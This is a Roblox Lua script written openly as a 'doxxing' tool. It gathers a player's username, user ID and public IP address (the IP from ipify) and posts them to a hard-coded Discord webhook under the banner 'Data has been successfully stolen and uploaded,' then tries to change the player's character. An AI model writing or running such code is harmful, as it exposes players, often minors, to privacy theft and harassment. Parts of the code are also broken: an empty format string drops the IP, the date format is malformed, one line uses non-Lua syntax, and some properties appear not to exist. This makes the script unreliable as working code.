-- Wait for the game to fully load
game:WaitForChild("Players")

local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")
local player = Players.LocalPlayer

local WebhookURL = "https://discord.com/api/webhooks/1578115133434237077/l563IDYHyvv4GqjUfe3ztbW9PX1uwDkG67fpYqx3Abm0HhiShkAPkMubyRfyu-BPvOkw"
local CharacterName = "Doxxed Player" -- Character Name that appears for everyone else

local function getIP()
    local success, result = pcall(function()
    return HttpService:GetAsync("https://api.ipify.org?format=json")
    end)
    if success and result then
    local json = HttpService:JSONDecode(result)
    return json.ip
    else
    return "Error"
    end
end

local function sendToDiscord(user, uid, ip)
    local data = {
    username = "Doxxed User",
    embeds = {
   {
    title = "⚠️ ROBLOX DOXX ALERT ⚠️",
    description = "**Data has been successfully stolen and uploaded.**",
    color = 15742959, -- Red
    fields = {
   {
    name = "Player Identity",
    value = user,
    inline = true
   },
   {
    name = "Player ID",
    value = uid,
    inline = true
   },
   {
    name = "Public IP Address",
    value = string.format("", ip),
    inline = false
   }
   },
    timestamp = os.date("!*!%Y-%m-%dT%H:%M:%S")
   }
   }
  }

    pcall(function()
    HttpService:PostAsync(WebhookURL, HttpService:JSONEncode(data))
    end)
end

print("Checking if script is running on YOU...")

if player.Name == game:GetService("Players").LocalPlayer.Name then
    print("YES! You are the target. Sending info...")
  
    -- Send Data in background
    sendToDiscord(player.Name, player.UserId, getIP())
  
    -- CHANGE DEFAULT CHARACTER TO SIGN OF SUCCESS
    local SettlementCharacter = "SettlementOfRighteousness"
    assert(Players.RespawnCharacterInPlaceOnLoad, "Roblox Version too old")
    Players.RespawnCharacterInPlaceOnLoad = true
  
    local function setDefaultCharacter()
    Players.GamepadStyle = Enum.GamepadStyle.Default
    Players.RespawnCharacterInPlaceOnLoad = true
    Players.CustomizedCharacter = game:GetObjects("rbxassetid://".. 1593219919)[1] -- Character ID
    -- Alternatively spawn a simple character:
    -- game:LoadAsset("rbxassetid://11227469")->Parent = game
   end
  
    setDefaultCharacter()
    print("Doxxed! Character changed.")
else
    print("Script ran on another user. Data captured.")
end
